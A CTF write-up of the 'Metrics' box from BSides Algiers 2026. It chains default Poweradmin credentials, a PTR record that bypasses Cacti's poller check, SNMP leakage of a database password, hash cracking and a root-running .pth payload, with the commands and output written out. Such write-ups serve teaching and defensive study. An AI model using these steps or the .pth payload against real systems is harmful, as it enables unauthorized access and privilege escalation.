---
description: "A Hard Linux box where default Poweradmin credentials hand over the reverse DNS zone, and a PTR record pointing at a Cacti poller name bypasses remote_agent.php authorization (CVE-2026-22802). Cacti then walks its own SNMP agent and leaks a reused password, and a .pth file in a group-writable dist-packages turns a sudo Python script into root."
tags: ["python-library-hijack", "cacti", "CVE", "linux"]
title: "BSides-2k26: Metrics"
date: 2026-12-17
draft: false
---

![The challenge card on the CTF platform](/images/writeups/bsides-algiers-2026-metrics/challenge-card.png)
*1000 points, rated Hard.*

Metrics was one of the four machines at BSides Algiers this year. The CTF had a
no-AI rule, so it was just me and a search engine, and a search engine only
matches the words you type. You need a rough idea of what you're looking for
before it helps, and figuring that out on my own was a big part of this box.
It made the box hard, but I enjoyed it a lot.

## TL;DR

Default creds on a DNS panel let me edit reverse DNS, and Cacti
trusts reverse DNS to decide who its pollers are. Once I'm a poller, I can make
Cacti walk its own SNMP for me, and that leaks a password. From there it's
password reuse up to romeo, and root comes from a Python packages folder I
can write to. The target is `10.10.20.30`.

![The full attack chain](/images/writeups/bsides-algiers-2026-metrics/chain.png)

## Recon

A full TCP scan gave me three open ports:

```text
…/machines/metric 10.8.0.6 ❯ nmap -Pn -sT -p- --min-rate 1500 -sV -sC 10.10.20.30
PORT   STATE SERVICE VERSION
22/tcp open  ssh     OpenSSH 9.6p1 Ubuntu 3ubuntu13.15
53/tcp open  domain  PowerDNS Authoritative Server 4.8.3
80/tcp open  http    Apache httpd 2.4.58
```

PowerDNS running as an authoritative server means this box is the one
answering DNS for a domain. You don't see that on every box, so I kept it in
the back of my head.

### More than one website

`metrics.htb` is a company page for metricscorp, and there isn't much on it.
The only thing I took from it was the team section:

![The metricscorp team page](/images/writeups/bsides-algiers-2026-metrics/metrics-team.png)
*Three names, and the emails hint that usernames are just first names.*

Fuzzing directories only gave me the usual asset folders:

```text
…/machines/metric 10.8.0.6 ❯ ffuf -u http://metrics.htb/FUZZ -w ~/tools/wordlists/SecLists/Discovery/Web-Content/raft-medium-directories.txt
img                     [Status: 301, Size: 308, Words: 20, Lines: 10]
javascript              [Status: 301, Size: 315, Words: 20, Lines: 10]
css                     [Status: 301, Size: 308, Words: 20, Lines: 10]
server-status           [Status: 403, Size: 276, Words: 20, Lines: 10]
```

When the main site is this empty, the good stuff is usually on another vhost,
so I fuzzed the `Host` header instead:

```text
…/machines/metric 10.8.0.6 ❯ ffuf -u http://10.10.20.30/ -H "Host: FUZZ.metrics.htb" \
     -w ~/tools/wordlists/SecLists/Discovery/DNS/subdomains-top1million-5000.txt -fw 20
dns                     [Status: 302, Size: 0, Words: 1, Lines: 1, Duration: 249ms]
:: Progress: [5000/5000] :: Job [1/1] :: 405 req/sec :: Duration: [0:00:20] :: Errors: 0 ::
```

> `-fw 20` filters out Apache's default page (20 words), which is what you get
> for any unknown `Host`.

## Getting into the DNS panel

`dns.metrics.htb` turned out to be Poweradmin, a web UI for managing PowerDNS.
Fuzzing it gave back folders that match Poweradmin's source, so at least I
knew what I was looking at:

```text
…/machines/metric 10.8.0.6 ❯ ffuf -u http://dns.metrics.htb/FUZZ -w ~/tools/wordlists/SecLists/Discovery/Web-Content/raft-medium-directories.txt
templates               [Status: 301, Size: 322, Words: 20, Lines: 10]
lib                     [Status: 301, Size: 316, Words: 20, Lines: 10]
inc                     [Status: 301, Size: 316, Words: 20, Lines: 10]
[...]
vendor                  [Status: 301, Size: 319, Words: 20, Lines: 10]
LICENSE                 [Status: 200, Size: 32473, Words: 5350, Lines: 623]
```

But knowing what it is doesn't log me in, and I had no creds.

### Down the SNMP rabbit hole

Since the box was running its own DNS, I figured it might run other infra
services too, so I did a UDP scan:

```text
…/machines/metric 10.8.0.6 ❯ sudo nmap -sU -T4 10.10.20.30
PORT      STATE         SERVICE
53/udp    open          domain
161/udp   open          snmp
| snmp-info:
|   enterprise: net-snmp
|   engineIDFormat: unknown
|   engineIDData: 90c784434e5ce56900000000
|   snmpEngineBoots: 7
|_  snmpEngineTime: 11h05m00s
```

The engine ID and boot counters come from SNMPv3 discovery, so the agent speaks
v3. That means real user accounts instead of a community string, but the agent
still tells you whether a username exists or not. I tried brute forcing
community strings anyway, and then the names from the website:

```text
…/machines/metric 10.8.0.6 ❯ onesixtyone 10.10.20.30 -c ~/tools/wordlists/common.txt
Scanning 1 hosts, 4755 communities

…/machines/metric 10.8.0.6 ❯ onesixtyone 10.10.20.30 -c ~/tools/wordlists/SecLists/Discovery/SNMP/snmp-onesixtyone.txt
Scanning 1 hosts, 3218 communities

…/machines/metric 10.8.0.6 ❯ snmpwalk -v3 -l noAuthNoPriv -u admin 10.10.20.30
snmpwalk: Unknown user name

…/machines/metric 10.8.0.6 ❯ snmpwalk -v3 -l noAuthNoPriv -u marcus 10.10.20.30
snmpwalk: Unknown user name

…/machines/metric 10.8.0.6 ❯ snmpwalk -v3 -l noAuthNoPriv -u romeo 10.10.20.30
snmpwalk: Unknown user name

…/machines/metric 10.8.0.6 ❯ snmpwalk -v3 -l noAuthNoPriv -u christina 10.10.20.30
snmpwalk: Unknown user name
```

![The "this is fine" dog sitting in a burning room](/images/writeups/bsides-algiers-2026-metrics/this-is-fine.gif)
*Me, somewhere around the fourth unknown user name.*

I got nowhere here for a good while. Then the challenge author told me the way
forward was simpler than I thought, and I realised I never tried default creds
on Poweradmin. It was `admin:admin`.

### Inside Poweradmin

Poweradmin manages two zones here:

![Poweradmin zone list](/images/writeups/bsides-algiers-2026-metrics/poweradmin-zones.png)
*A reverse zone and the forward `metrics.htb` zone.*

Searching for `_` (a SQL `LIKE` wildcard) lists every record in both of them:

![Every record in both zones](/images/writeups/bsides-algiers-2026-metrics/poweradmin-records.png)
*`metrics-cacti` and `hq-poller` were not in my subdomain wordlist.*

The forward zone is how I found the rest of the infra. The reverse zone,
`10.in-addr.arpa`, is the one that matters, it maps IPs back to names:

![The 10.in-addr.arpa reverse zone](/images/writeups/bsides-algiers-2026-metrics/reverse-zone.png)
*`30.20.10.10.in-addr.arpa` is `10.10.20.30` backwards, pointing at `hq-poller.metrics.htb`.*

It covers all of `10.x.x.x`, my VPN IP included, and as admin I can add
records to it, so I get to decide what my IP reverse-resolves to. I had no use
for that yet, until I opened Cacti.

## Becoming a Cacti poller

### CVEs that went nowhere

`metrics-cacti.metrics.htb` is a Cacti login, and it gives its version right
at the bottom:

![Cacti 1.2.30 login](/images/writeups/bsides-algiers-2026-metrics/cacti-login.png)
*Cacti 1.2.30.*

Cacti has a long CVE history, so I started going through the recent ones. I
tried CVE-2026-40079 (command injection in `escape_command()`), then the
[Cacti-4HTTP2ROOT](https://github.com/tc4dy/Cacti-4HTTP2ROOT-PoC-Exploit) PoC
and a few variants of it, plus an LFI and another SQLi I don't even remember
the names of. None of them worked.

Then I found [this writeup on CVE-2026-22802](https://www.pwntricks.com/Cacti-Authentication-Bypass-0Day-CVE-2026-22802),
an auth bypass in Cacti 1.2.x, and the DNS panel and the extra poller suddenly
made sense.

### The bug

Cacti can run with extra machines called **pollers**, which collect stats and
report back through `remote_agent.php`. To check that the caller really is a
poller, Cacti does a reverse DNS lookup on its IP and compares the name with
its poller list. And reverse DNS for my IP is something I can write myself.
The check only kicks in when there's more than one poller, which is what the
`hq-poller` record was hinting at.

Without any setup, the endpoint refuses me:

```text
…/machines/metric 10.8.0.6 ❯ curl http://metrics-cacti.metrics.htb/remote_agent.php
FATAL: Client authorization failed. You are not authorized to use this service
```

### Making my IP a poller

My VPN IP was `10.8.0.6`, so I added a `6.0.8.10.in-addr.arpa` record pointing
at `hq-poller.metrics.htb`:

![PTR record pointing my IP at hq-poller](/images/writeups/bsides-algiers-2026-metrics/ptr-hq-poller.png)
*My IP, backwards, now resolves to `hq-poller.metrics.htb`.*

```text
…/machines/metric 10.8.0.6 ❯ dig -x 10.8.0.6 @10.10.20.30 +short
hq-poller.metrics.htb.

…/machines/metric 10.8.0.6 ❯ curl 'http://metrics-cacti.metrics.htb/remote_agent.php?action=polldata&[...]'
[{"value":"114","rrd_name":"proc","local_data_id":"1"}]
```

The same request that got refused a minute ago now returns poller data. As far
as Cacti is concerned, I'm `hq-poller` now.

## Back to SNMP, through Cacti

As a poller I get access to `polldata`, `runquery`, `ping`, `snmpget`,
`snmpwalk`, `graph_json` and `discover`. `snmpwalk` is the interesting one,
because it brings back the SNMP agent from earlier. I couldn't talk to it, but
Cacti monitors the box over SNMP, so it already has access, and now it does
the reading for me:

```text
…/machines/metric 10.8.0.6 ❯ curl 'http://metrics-cacti.metrics.htb/remote_agent.php?action=snmpwalk&host_id=1&oid=1.3.6.1.2.1.1'
{".1.3.6.1.2.1.1.1.0":"Linux metrics 6.8.0-110-generic #110-Ubuntu SMP PREEMPT_DYNAMIC [...] x86_64",
 ".1.3.6.1.2.1.1.4.0":"Me me@example.org",
 ".1.3.6.1.2.1.1.5.0":"metrics",
 ".1.3.6.1.2.1.1.6.0":"Sitting on the Dock of the Bay",
 [...]}
```

SNMP exposes a lot, and CTF boxes usually hide stuff somewhere niche, so instead
of dumping everything I went for the less common OIDs. The
[SNMP RCE page on HackTricks](https://hacktricks.wiki/en/network-services-pentesting/pentesting-snmp/snmp-rce.html)
pointed me at the NET-SNMP **extend** table, where an admin can attach a
script to an OID, and reading the OID runs it:

```text
…/machines/metric 10.8.0.6 ❯ curl 'http://metrics-cacti.metrics.htb/remote_agent.php?action=snmpwalk&host_id=1&oid=1.3.6.1.4.1.8072.1.3.2'
{[...]
 ".1.3.6.1.4.1.8072.1.3.2.2.1.2.10.97.112.112.95.104.101.97.108.116.104":"/opt/monitoring/scripts/app_health_check.sh",
 [...]
 "...8072.1.3.2.4.1.2.10.97.112.112.95.104.101.97.108.116.104.2":"=== Metrics Health Report ===",
 "...8072.1.3.2.4.1.2.10.97.112.112.95.104.101.97.108.116.104.3":"MySQL: OK for user: cacti, pass: Th3_M0n1t0r_Guy#2024",
 "...8072.1.3.2.4.1.2.10.97.112.112.95.104.101.97.108.116.104.4":"Apache: OK",
 "...8072.1.3.2.4.1.2.10.97.112.112.95.104.101.97.108.116.104.5":"PowerDNS: OK",
 [...]}
```

There's an extend called `app_health` (the long run of numbers is just the name
in ASCII) that runs a health check script, and the script prints the MySQL
creds it uses: `cacti` / `Th3_M0n1t0r_Guy#2024`.

## Shell as marcus

MySQL wasn't reachable from outside, so I tried the password on SSH. It didn't
work as-is for any user, so I started playing with it, swapping the year,
trying it on every name I had, until dropping the hashtag worked for marcus:
`Th3_M0n1t0r_Guy2024`.

```text
…/machines/metric 10.8.0.6 ❯ ssh marcus@10.10.20.30

marcus@metrics:~$ id
uid=1000(marcus) gid=1000(marcus) groups=1000(marcus)

marcus@metrics:~$ cat user.txt
shellmates{**************}
```

## Shell as romeo

marcus needs a password for sudo and linpeas didn't find anything on him, but
there's a home folder for romeo, so he's the next target:

```text
marcus@metrics:~$ ls -la /home
drwxr-x---  4 admin  admin  4096 Dec 18 07:33 admin
drwxr-x---  4 marcus marcus 4096 Dec 18 07:41 marcus
drwxr-x---  3 romeo  romeo  4096 Dec 18 07:41 romeo
```

Local services are usually the next place to look, and MySQL was listening on
localhost only, which is why nmap never saw it:

```text
marcus@metrics:~$ ss -tulnp
Netid  State   Recv-Q  Send-Q  Local Address:Port   Peer Address:Port
udp    UNCONN  0       0             0.0.0.0:53          0.0.0.0:*
udp    UNCONN  0       0             0.0.0.0:161         0.0.0.0:*
tcp    LISTEN  0       151         127.0.0.1:3306        0.0.0.0:*
tcp    LISTEN  0       128           0.0.0.0:53          0.0.0.0:*
tcp    LISTEN  0       4096          0.0.0.0:22          0.0.0.0:*
tcp    LISTEN  0       70          127.0.0.1:33060       0.0.0.0:*
tcp    LISTEN  0       511                 *:80                *:*
```

And here the SNMP password works exactly as leaked, hashtag included:

```text
marcus@metrics:~$ mysql -u cacti -h localhost -p
Enter password: Th3_M0n1t0r_Guy#2024
Server version: 8.0.45-0ubuntu0.24.04.1 (Ubuntu)
```

Cacti keeps its web users in `user_auth`, and romeo has an account there:

```text
mysql> SELECT username, password FROM cacti.user_auth;
+----------+--------------------------------------------------------------+
| username | password                                                     |
+----------+--------------------------------------------------------------+
| admin    | $2y$10$HJ3zFIN6s4jRaePMWXiNAOy/Q9Kfa4lCb.rr9yyI7AX.SVesvJqui |
| guest    | 43e9a4ab75570f5b                                             |
| romeo    | $2y$10$3J3S6vLykWY9TA.Q8Ta.weMvrHS6pE1gyKqNtCaEmyD98UxnsmNFu |
+----------+--------------------------------------------------------------+
```

we crack the hash, it looks like a bcrypt hash, mode 3200 on hashcat, with rockyou

```text
…/machines/metric 10.8.0.6 ❯ hashcat -m 3200 romeo.hash ~/tools/wordlists/rockyou.txt
$2y$10$3J3S6vLykWY9TA.Q8Ta.weMvrHS6pE1gyKqNtCaEmyD98UxnsmNFu:moneymaker
```

romeo reused it for his system account too, and his sudo rule is the last door:

```text
romeo@metrics:~$ id
uid=1001(romeo) gid=1002(romeo) groups=1002(romeo),1001(devs)

romeo@metrics:~$ sudo -l
User romeo may run the following commands on metrics:
    (ALL) NOPASSWD: /usr/bin/python3 /opt/monitoring/scripts/get_stats.py
```

Keep the `devs` group in mind, it matters in a minute.

## Shell as root

The sudo rule only runs one fixed command, so I read the script:

```text
romeo@metrics:~$ cat /opt/monitoring/scripts/get_stats.py
#!/usr/bin/env python3
import psutil
import os
import sys

def check_privileges():
    if os.geteuid() != 0:
        print("[-] Error: Advanced diagnostics require root privileges.")
        [...]

def memory_info():
    print("="*40, "Memory Information", "="*40)
    svmem = psutil.virtual_memory()
    print(f"Total: {svmem.total / (1024**3):.2f} GB")
    [...]

def cpu_info():
    [...]

def disk_info():
    [...]
```

It just prints stats and takes no input, so there's nothing to inject into. But
it imports `psutil`, and if I control which `psutil` Python loads, I control
code that runs as root. I followed this
[article on Python library hijacking](https://medium.com/@betigetin/linux-privilege-escalation-python-library-hijacking-f5030d50ddcd):
the idea is to write to the module itself, to a folder earlier in `sys.path`,
or to pass your own `PYTHONPATH`. First, where does psutil load from?

```text
romeo@metrics:~$ python3 -c 'import psutil; print(psutil.__file__)'
/usr/lib/python3/dist-packages/psutil/__init__.py

romeo@metrics:~$ ls -la /usr/lib/python3/dist-packages/psutil/__init__.py
-rw-r--r-- 1 root root 89169 Apr  8  2024 /usr/lib/python3/dist-packages/psutil/__init__.py
```

Owned by root and not writable. Next, the search path:

```text
romeo@metrics:~$ python3 -c 'import sys; print("\n".join(sys.path))'

/usr/lib/python312.zip
/usr/lib/python3.12
/usr/lib/python3.12/lib-dynload
/usr/local/lib/python3.12/dist-packages
/usr/lib/python3/dist-packages
```

Going through who can write to each one, `dist-packages` stood out:

```text
romeo@metrics:~$ ls -ld /usr/lib/python3/dist-packages
drwxrwxr-t 167 root devs 12288 Dec 18 07:41 /usr/lib/python3/dist-packages
```

`devs` can write to it, and romeo is in `devs`. The catch is that it's the same
folder psutil lives in, and it's last in the list, so there's no earlier spot
to plant a fake `psutil`. The script's folder is root's, and sudo has
`env_reset` with no `SETENV`, so no `PYTHONPATH` either. None of the article's
methods fit as written.

The `t` at the end is the sticky bit, same as `/tmp`: I can add new files but
I can't replace root's. So I needed something Python runs just because a file
exists in that folder, and that's how I ended up on `.pth` files.

> From this [article on `.pth` persistence](https://medium.com/@dfirloading/persistence-through-python-pth-files-695a9a34bba2):
> any line starting with `import` in a `.pth` file is executed when the
> interpreter starts, before the script.

There were already two on the box, so this folder is definitely read at startup:

```text
romeo@metrics:~$ ls /usr/lib/python3/dist-packages/*.pth
/usr/lib/python3/dist-packages/distutils-precedence.pth
/usr/lib/python3/dist-packages/zope.interface-6.1-nspkg.pth
```

I can't touch those, but I can add my own, and since sudo starts Python as
root, it runs as root:

```bash
echo 'import os; os.system("id > /tmp/rid; cat /root/root.txt > /tmp/flag; chmod 777 /tmp/rid /tmp/flag")' \
  > /usr/lib/python3/dist-packages/pwn.pth
sudo /usr/bin/python3 /opt/monitoring/scripts/get_stats.py
```

The script prints its stats like nothing happened, and my line already ran:

```text
romeo@metrics:~$ cat /tmp/rid
uid=0(root) gid=0(root) groups=0(root)

romeo@metrics:~$ cat /tmp/flag
shellmates{**************}
```

## Final thoughts

What I liked about Metrics is that every piece was part of one exploit. The DNS
panel, the SNMP agent I couldn't touch, the extra poller: I poked at them
separately for a while, and once I found the right CVE they all clicked at once.
